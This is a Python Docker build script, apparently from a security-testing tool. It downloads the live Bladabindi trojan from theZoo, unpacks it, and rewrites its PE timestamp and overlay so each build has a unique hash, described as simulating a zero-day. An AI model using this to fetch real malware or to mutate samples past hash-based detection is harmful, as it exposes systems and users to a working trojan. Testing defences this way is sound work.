"""
Runs at Docker build time — downloads Bladabindi from theZoo, modifies the
PE to create a unique hash (zero-day simulation), stores in /app/samples/.
Never executed on the developer's machine.
"""
import urllib.request, zipfile, io, os, struct, random, time, sys

os.makedirs("/app/samples", exist_ok=True)
out = "/app/samples/bladabindi.exe"

url = "https://raw.githubusercontent.com/ytisf/theZoo/master/malware/Binaries/Trojan.Bladabindi/Trojan.Bladabindi.zip"

try:
    print("[PAPT] Downloading Bladabindi from theZoo...")
    with urllib.request.urlopen(url, timeout=30) as r:
        raw = r.read()

    z = zipfile.ZipFile(io.BytesIO(raw))
    names = z.namelist()
    exe_name = next((n for n in names if n.lower().endswith(".exe")), names[0])
    data = bytearray(z.read(exe_name, pwd=b"infected"))
    print(f"[PAPT] Extracted: {exe_name} ({len(data)} bytes)")

    # Modify PE compile timestamp — does not affect .NET execution
    if data[:2] == b"MZ":
        pe_off = struct.unpack_from("<I", data, 0x3C)[0]
        if 0 < pe_off < len(data) - 24 and data[pe_off:pe_off+4] == b"PE\x00\x00":
            struct.pack_into("<I", data, pe_off + 8, int(time.time()) & 0xFFFFFFFF)
            print("[PAPT] PE timestamp modified")

    # Append random overlay — changes SHA256, doesn't affect .NET execution
    data += b"\x00PAPT_REAL_SAMPLE\x00" + bytes(random.randint(0, 255) for _ in range(128))

    with open(out, "wb") as f:
        f.write(bytes(data))
    print(f"[PAPT] Sample ready: {out} ({len(data)} bytes) — unique hash per build")

except Exception as e:
    print(f"[PAPT WARNING] Could not prepare real sample: {e}", file=sys.stderr)
    # Write placeholder so the endpoint still responds with something
    with open(out, "wb") as f:
        f.write(b"MZ\x00" * 20 + b"PAPT_SAMPLE_UNAVAILABLE")
    print("[PAPT] Placeholder written — rebuild to retry", file=sys.stderr)
